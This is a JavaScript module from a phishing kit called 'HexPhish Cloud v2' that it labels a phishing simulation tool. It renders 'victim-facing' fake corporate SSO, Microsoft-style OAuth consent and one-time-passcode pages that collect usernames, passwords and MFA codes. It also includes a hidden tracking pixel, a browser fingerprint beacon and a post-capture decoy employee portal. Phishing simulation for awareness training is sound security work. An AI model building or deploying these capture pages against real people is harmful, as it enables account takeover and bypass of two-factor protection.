/**
 * HexPhish Cloud v2 — victim-facing pages (login, OTP, portal, OAuth-style),
 * custom template rendering, device fingerprint collector, PWA assets.
 * Author: hexvora777
 */
import { esc } from "./util.js";

/** Client-side device fingerprint collector; fills #fpField and beacons /track/fp. */
export function fpScript(campaign, target, variant) {
  const cfg = JSON.stringify({ c: campaign, u: target, v: variant }).replace(/</g, "\\u003c");
  return `<script>
(function(){
  try {
    var cfg = ${cfg};
    var fp = {
      screen: (screen.width||0) + "x" + (screen.height||0),
      avail: (screen.availWidth||0) + "x" + (screen.availHeight||0),
      depth: screen.colorDepth || 0,
      dpr: window.devicePixelRatio || 1,
      tz: "", locale: navigator.language || "",
      langs: (navigator.languages || []).join(","),
      platform: navigator.platform || "", touch: navigator.maxTouchPoints || 0,
      cores: navigator.hardwareConcurrency || 0, memory: navigator.deviceMemory || 0,
      webdriver: navigator.webdriver === true, dnt: navigator.doNotTrack || "",
      cookies: navigator.cookieEnabled, referrer: document.referrer || "",
      page: location.pathname + location.search
    };
    try { fp.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) {}
    try {
      var gl = document.createElement("canvas").getContext("webgl") || document.createElement("canvas").getContext("experimental-webgl");
      if (gl) {
        var dbg = gl.getExtension("WEBGL_debug_renderer_info");
        if (dbg) { fp.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL); fp.gpu_vendor = gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL); }
      }
    } catch (e) {}
    var field = document.getElementById("fpField");
    var text = JSON.stringify(fp);
    if (field) field.value = text;
    var payload = JSON.stringify({ c: cfg.c, u: cfg.u, v: cfg.v, fp: fp });
    if (navigator.sendBeacon) {
      try { navigator.sendBeacon("/track/fp", new Blob([payload], { type: "application/json" })); return; } catch (e) {}
    }
    fetch("/track/fp", { method: "POST", keepalive: true, headers: { "Content-Type": "application/json" }, body: payload }).catch(function(){});
  } catch (e) {}
})();
</script>`;
}

function injectBeforeBody(html, snippet) {
  if (!snippet) return html;
  if (/<\/body>/i.test(html)) return html.replace(/<\/body>/i, snippet + "\n</body>");
  return html + "\n" + snippet;
}

export function renderTemplate(html, vars, tail = "") {
  let out = String(html || "");
  for (const [key, value] of Object.entries(vars)) {
    out = out.split("{{" + key + "}}").join(String(value ?? ""));
  }
  return injectBeforeBody(out, tail);
}

function turnstileWidget(settings) {
  if (!settings.turnstile_site_key) return "";
  return `<div class="cf-turnstile" data-sitekey="${esc(settings.turnstile_site_key)}" style="margin-bottom:14px"></div>
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer></script>`;
}

// ---------------------------------------------------------------- default pages

function defaultLoginHtml({ settings, campaign, target, variant }) {
  const siteTitle = settings.site_title || "Northwind Connect";
  const initial = esc(siteTitle.trim().charAt(0).toUpperCase() || "H");
  const trackPixel = `/track/open.gif?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}`;
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(siteTitle)} — Sign in</title>
<style>
  * { box-sizing: border-box; }
  body {
    margin: 0; min-height: 100vh; display: grid; place-items: center;
    font-family: "Segoe UI", system-ui, -apple-system, Roboto, sans-serif;
    background: linear-gradient(135deg, #0b3d6b 0%, #1268a8 55%, #3aa0d8 100%);
    padding: 24px;
  }
  .card {
    width: 100%; max-width: 380px; background: #fff; border-radius: 10px;
    padding: 34px 30px 26px; box-shadow: 0 18px 50px rgba(0, 0, 0, .35);
  }
  .logo { display: flex; align-items: center; gap: 10px; margin-bottom: 22px; }
  .logo-mark {
    width: 36px; height: 36px; border-radius: 8px; display: grid; place-items: center;
    background: #1268a8; color: #fff; font-weight: 700; font-size: 19px;
  }
  .logo-name { font-size: 19px; font-weight: 600; color: #1b1f24; letter-spacing: -.2px; }
  h1 { font-size: 22px; margin: 0 0 6px; color: #1b1f24; font-weight: 600; }
  .sub { margin: 0 0 22px; color: #5b6570; font-size: 13px; }
  label { display: block; font-size: 12px; font-weight: 600; color: #3a424b; margin-bottom: 6px; }
  input[type=email], input[type=password], input[type=text] {
    width: 100%; padding: 11px 12px; font-size: 14px; border: 1px solid #c9d1d9;
    border-radius: 6px; outline: none; margin-bottom: 16px; background: #fff;
  }
  input:focus { border-color: #1268a8; box-shadow: 0 0 0 3px rgba(18, 104, 168, .16); }
  .row { display: flex; align-items: center; justify-content: space-between; margin-bottom: 20px; font-size: 12.5px; }
  .row label { display: inline-flex; align-items: center; gap: 6px; margin: 0; font-weight: 400; color: #3a424b; }
  a { color: #1268a8; text-decoration: none; }
  button {
    width: 100%; padding: 11px; border: 0; border-radius: 6px; background: #1268a8;
    color: #fff; font-size: 14.5px; font-weight: 600; cursor: pointer;
  }
  button:hover { background: #0e568c; }
  .foot { margin-top: 22px; text-align: center; font-size: 11.5px; color: #8a949e; }
</style>
</head>
<body>
  <div class="card">
    <div class="logo">
      <div class="logo-mark">${initial}</div>
      <div class="logo-name">${esc(siteTitle)}</div>
    </div>
    <h1>Sign in</h1>
    <p class="sub">Use your work account to continue to the employee portal.</p>
    <form action="/login" method="post" autocomplete="on">
      <input type="hidden" name="campaign" value="${esc(campaign)}">
      <input type="hidden" name="target" value="${esc(target)}">
      <input type="hidden" name="variant" value="${esc(variant)}">
      <input type="hidden" name="fp" id="fpField" value="">
      <label for="username">Work email</label>
      <input id="username" name="username" type="email" placeholder="name@example.com" required autofocus>
      <label for="password">Password</label>
      <input id="password" name="password" type="password" placeholder="Enter your password" required>
      ${turnstileWidget(settings)}
      <div class="row">
        <label><input type="checkbox" name="remember" checked> Keep me signed in</label>
        <a href="#">Forgot password?</a>
      </div>
      <button type="submit">Sign in</button>
    </form>
    <div class="foot">${esc(siteTitle)} · Employee SSO</div>
  </div>
  <img src="${esc(trackPixel)}" width="1" height="1" alt="" style="position:absolute;width:1px;height:1px;opacity:0">
</body>
</html>`;
}

function oauthConsentHtml({ settings, campaign, target, variant }) {
  const siteTitle = settings.site_title || "Northwind Connect";
  const trackPixel = `/track/open.gif?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}`;
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in to continue — ${esc(siteTitle)}</title>
<style>
  * { box-sizing: border-box; }
  body { margin: 0; min-height: 100vh; display: grid; place-items: center; background: #f3f2f1; font-family: "Segoe UI", system-ui, sans-serif; padding: 20px; }
  .card { background: #fff; width: 100%; max-width: 400px; border-radius: 8px; padding: 32px 30px 24px; box-shadow: 0 2px 14px rgba(0,0,0,.14); }
  .mark { width: 34px; height: 34px; border-radius: 6px; background: #0f6cbd; color: #fff; display: grid; place-items: center; font-weight: 700; margin-bottom: 16px; }
  h1 { font-size: 21px; margin: 0 0 8px; color: #1b1f24; font-weight: 600; }
  p.lead { font-size: 13px; color: #5b6570; margin: 0 0 18px; line-height: 1.45; }
  .scope { border: 1px solid #e1dfdd; border-radius: 6px; padding: 11px 12px; font-size: 12.5px; color: #3a424b; margin-bottom: 18px; background: #faf9f8; }
  .scope b { display: block; margin-bottom: 4px; color: #1b1f24; }
  input[type=email], input[type=password], input[type=text] { width: 100%; padding: 10px 11px; font-size: 14px; border: 1px solid #8a8886; border-radius: 4px; margin-bottom: 14px; outline: none; }
  input:focus { border-color: #0f6cbd; box-shadow: 0 0 0 2px rgba(15,108,189,.18); }
  button { width: 100%; padding: 10px; border: 0; border-radius: 4px; background: #0f6cbd; color: #fff; font-weight: 600; font-size: 14px; cursor: pointer; }
  .foot { font-size: 11.5px; color: #8a949e; margin-top: 18px; text-align: center; }
</style>
</head>
<body>
  <div class="card">
    <div class="mark">${esc(siteTitle.charAt(0).toUpperCase())}</div>
    <h1>Sign in to continue</h1>
    <p class="lead">${esc(siteTitle)} wants to use your account to sign you in and read your profile.</p>
    <div class="scope"><b>Requested permissions</b>Sign you in · Read your profile · Maintain access to data you give it</div>
    <form action="/login" method="post">
      <input type="hidden" name="campaign" value="${esc(campaign)}">
      <input type="hidden" name="target" value="${esc(target)}">
      <input type="hidden" name="variant" value="${esc(variant)}">
      <input type="hidden" name="fp" id="fpField" value="">
      <input name="username" type="email" placeholder="Email, phone or Skype" required autofocus autocomplete="username">
      <input name="password" type="password" placeholder="Password" required autocomplete="current-password">
      ${turnstileWidget(settings)}
      <button type="submit">Sign in</button>
    </form>
    <div class="foot">${esc(siteTitle)} · Single sign-on</div>
  </div>
  <img src="${esc(trackPixel)}" width="1" height="1" alt="" style="position:absolute;width:1px;height:1px;opacity:0">
</body>
</html>`;
}

/**
 * Pick the landing page for a request considering A/B testing and campaign template.
 * Returns { html, variant }.
 */
export function renderLoginPage(settings, { campaign, target, variant, campaignRow = null }) {
  const siteTitle = settings.site_title || "Northwind Connect";
  const pixel = `/track/open.gif?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}`;
  let chosen = variant || "a";
  const abOn = settings.ab_test === "1" && settings.landing_html && settings.landing_b_html;
  if (abOn && chosen !== "b") chosen = chosen === "c" ? "c" : (Math.random() < 0.5 ? "a" : "b");
  else if (!abOn) chosen = "a";

  let html;
  const template = campaignRow?.template || "";
  if (abOn) {
    const custom = chosen === "b" ? settings.landing_b_html : settings.landing_html;
    html = renderTemplate(custom, {
      campaign: esc(campaign), target: esc(target), variant: chosen,
      site_title: esc(siteTitle), pixel_url: esc(pixel),
      turnstile: turnstileWidget(settings),
    });
  } else if (template === "custom" && settings.landing_html) {
    html = renderTemplate(settings.landing_html, {
      campaign: esc(campaign), target: esc(target), variant: chosen,
      site_title: esc(siteTitle), pixel_url: esc(pixel),
      turnstile: turnstileWidget(settings),
    });
  } else if (template === "oauth") {
    html = oauthConsentHtml({ settings, campaign, target, variant: chosen });
  } else {
    html = defaultLoginHtml({ settings, campaign, target, variant: chosen });
  }
  html = injectBeforeBody(html, fpScript(campaign, target, chosen));
  return { html, variant: chosen };
}

export function renderOtpPage(settings, { campaign, target, variant, error = "" }) {
  let custom = settings.otp_html;
  if (custom) {
    const html = renderTemplate(custom, {
      campaign: esc(campaign), target: esc(target), variant: esc(variant),
      site_title: esc(settings.site_title || "Northwind Connect"),
      error: esc(error),
    });
    return injectBeforeBody(html, fpScript(campaign, target, variant));
  }
  const siteTitle = settings.site_title || "Northwind Connect";
  const html = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(siteTitle)} — ${esc(settings.otp_label || "Verify your identity")}</title>
<style>
  * { box-sizing: border-box; }
  body { margin: 0; min-height: 100vh; display: grid; place-items: center; background: linear-gradient(135deg, #0b3d6b 0%, #1268a8 55%, #3aa0d8 100%); font-family: "Segoe UI", system-ui, sans-serif; padding: 24px; }
  .card { background: #fff; width: 100%; max-width: 380px; border-radius: 10px; padding: 32px 30px 26px; box-shadow: 0 18px 50px rgba(0,0,0,.35); }
  .logo { display: flex; align-items: center; gap: 10px; margin-bottom: 20px; }
  .logo-mark { width: 36px; height: 36px; border-radius: 8px; display: grid; place-items: center; background: #1268a8; color: #fff; font-weight: 700; }
  .logo-name { font-size: 18px; font-weight: 600; color: #1b1f24; }
  h1 { font-size: 20px; margin: 0 0 6px; color: #1b1f24; }
  p { font-size: 13px; color: #5b6570; margin: 0 0 20px; line-height: 1.45; }
  input[type=text] { width: 100%; padding: 12px; font-size: 20px; letter-spacing: 6px; text-align: center; border: 1px solid #c9d1d9; border-radius: 6px; margin-bottom: 14px; outline: none; }
  input[type=text]:focus { border-color: #1268a8; box-shadow: 0 0 0 3px rgba(18,104,168,.16); }
  button { width: 100%; padding: 11px; border: 0; border-radius: 6px; background: #1268a8; color: #fff; font-weight: 600; font-size: 14px; cursor: pointer; }
  .err { background: #fdecec; color: #a12622; padding: 9px 11px; border-radius: 6px; font-size: 12.5px; margin-bottom: 14px; }
  .foot { margin-top: 18px; text-align: center; font-size: 11.5px; color: #8a949e; }
</style>
</head>
<body>
  <div class="card">
    <div class="logo"><div class="logo-mark">${esc(siteTitle.charAt(0).toUpperCase())}</div><div class="logo-name">${esc(siteTitle)}</div></div>
    <h1>${esc(settings.otp_label || "Verify your identity")}</h1>
    <p>We sent a verification code to your registered authenticator or phone. Enter the code below to continue.</p>
    ${error ? `<div class="err">${esc(error)}</div>` : ""}
    <form action="/otp" method="post" autocomplete="off">
      <input type="hidden" name="campaign" value="${esc(campaign)}">
      <input type="hidden" name="target" value="${esc(target)}">
      <input type="hidden" name="variant" value="${esc(variant)}">
      <input name="otp" type="text" inputmode="numeric" maxlength="12" placeholder="••••••" required autofocus>
      <button type="submit">Verify</button>
    </form>
    <div class="foot">${esc(siteTitle)} · Account protection</div>
  </div>
</body>
</html>`;
  return injectBeforeBody(html, fpScript(campaign, target, variant));
}

export function renderPortalPage(settings, user) {
  const html = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(settings.site_title || "Northwind")} Employee Portal</title>
<style>
  * { box-sizing: border-box; }
  body { margin: 0; font-family: "Segoe UI", system-ui, -apple-system, Roboto, sans-serif; background: #f2f5f8; color: #1b1f24; }
  header { background: #0b3d6b; color: #fff; padding: 14px 22px; display: flex; align-items: center; justify-content: space-between; }
  .brand { display: flex; align-items: center; gap: 10px; font-weight: 600; }
  .brand-mark { width: 30px; height: 30px; border-radius: 7px; background: #3aa0d8; display: grid; place-items: center; font-weight: 700; }
  main { max-width: 860px; margin: 26px auto; padding: 0 16px; }
  .welcome { background: #fff; border-radius: 10px; padding: 22px; box-shadow: 0 4px 18px rgba(15, 40, 70, .08); margin-bottom: 18px; }
  .welcome h1 { margin: 0 0 6px; font-size: 20px; overflow-wrap: anywhere; }
  .welcome p { margin: 0; color: #5b6570; font-size: 13.5px; }
  .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 14px; }
  .tile { background: #fff; border-radius: 10px; padding: 16px 18px; box-shadow: 0 4px 18px rgba(15, 40, 70, .06); }
  .tile h2 { margin: 0 0 6px; font-size: 15px; }
  .tile p { margin: 0; color: #5b6570; font-size: 13px; line-height: 1.45; }
</style>
</head>
<body>
  <header>
    <div class="brand"><div class="brand-mark">${esc((settings.site_title || "N").charAt(0).toUpperCase())}</div> ${esc(settings.site_title || "Northwind")}</div>
    <div style="font-size:13px;opacity:.85">Employee Portal</div>
  </header>
  <main>
    <section class="welcome">
      <h1>Welcome, ${esc(user || "there")}</h1>
      <p>You are signed in to the ${esc(settings.site_title || "Northwind")} intranet. Your session is active.</p>
    </section>
    <section class="grid">
      <div class="tile"><h2>Payroll</h2><p>View your latest payslip and update bank details before the end of the month.</p></div>
      <div class="tile"><h2>Time off</h2><p>Request leave and check your remaining annual allowance.</p></div>
      <div class="tile"><h2>IT Service Desk</h2><p>Report an issue, request software, or check open support tickets.</p></div>
      <div class="tile"><h2>Company Directory</h2><p>Find colleagues, teams, and office locations across the organisation.</p></div>
    </section>
  </main>
</body>
</html>`;
  if (settings.portal_html) {
    return renderTemplate(settings.portal_html, {
      site_title: esc(settings.site_title || "Northwind"),
      user: esc(user || ""),
    });
  }
  return html;
}

export function renderErrorPage(settings, title = "Service unavailable", message = "This link is no longer available.") {
  const siteTitle = settings.site_title || "HexPhish";
  return `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(siteTitle)}</title>
<style>
  body { margin:0; min-height:100vh; display:grid; place-items:center; background:#f2f5f8; font-family:"Segoe UI",system-ui,sans-serif; color:#1b1f24; padding:24px; }
  .box { background:#fff; border-radius:10px; padding:28px 26px; max-width:400px; box-shadow:0 6px 24px rgba(15,40,70,.08); text-align:center; }
  h1 { font-size:19px; margin:0 0 8px; } p { font-size:13.5px; color:#5b6570; margin:0; line-height:1.5; }
</style></head>
<body><div class="box"><h1>${esc(title)}</h1><p>${esc(message)}</p></div></body></html>`;
}

// ---------------------------------------------------------------- PWA assets

export const MANIFEST = {
  name: "HexPhish Console",
  short_name: "HexPhish",
  description: "Cloud phishing simulation dashboard — captures, campaigns, analytics and alerts.",
  start_url: "/admin",
  scope: "/",
  display: "standalone",
  background_color: "#0d1117",
  theme_color: "#0d1117",
  orientation: "portrait-primary",
  icons: [
    { src: "/icon.svg", sizes: "any", type: "image/svg+xml", purpose: "any" },
    { src: "/icon.svg", sizes: "any", type: "image/svg+xml", purpose: "maskable" },
  ],
  shortcuts: [
    { name: "Captures", url: "/admin#captures" },
    { name: "Campaigns", url: "/admin#campaigns" },
    { name: "Analytics", url: "/admin#analytics" },
  ],
  share_target: {
    action: "/admin",
    method: "GET",
    params: { title: "title", text: "text", url: "url" },
  },
};

export const ICON_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512">
  <rect width="512" height="512" rx="96" fill="#0d1117"/>
  <path d="M148 118v116h216V118h-58v64H206v-64z" fill="#1f6feb"/>
  <path d="M148 394V278h216v116h-58v-64H206v64z" fill="#58a6ff"/>
  <circle cx="256" cy="256" r="26" fill="#f0f6fc"/>
</svg>`;

export const SERVICE_WORKER = `/* HexPhish Console service worker — offline shell for the PWA dashboard */
const CACHE = "hexphish-shell-v2";
const SHELL = ["/admin", "/admin/assets/app.js", "/admin/assets/app.css", "/manifest.webmanifest", "/icon.svg"];

self.addEventListener("install", (event) => {
  event.waitUntil(caches.open(CACHE).then((c) => c.addAll(SHELL)).then(() => self.skipWaiting()));
});

self.addEventListener("activate", (event) => {
  event.waitUntil(
    caches.keys().then((keys) => Promise.all(keys.filter((k) => k !== CACHE).map((k) => caches.delete(k)))).then(() => self.clients.claim())
  );
});

self.addEventListener("fetch", (event) => {
  const req = event.request;
  if (req.method !== "GET") return;
  const url = new URL(req.url);
  if (url.pathname.startsWith("/api/") || url.pathname.startsWith("/track/") || url.pathname === "/login" || url.pathname === "/otp") return;
  if (SHELL.includes(url.pathname)) {
    event.respondWith(
      fetch(req).then((res) => {
        const copy = res.clone();
        caches.open(CACHE).then((c) => c.put(req, copy));
        return res;
      }).catch(() => caches.match(req).then((hit) => hit || caches.match("/admin")))
    );
  }
});
`;
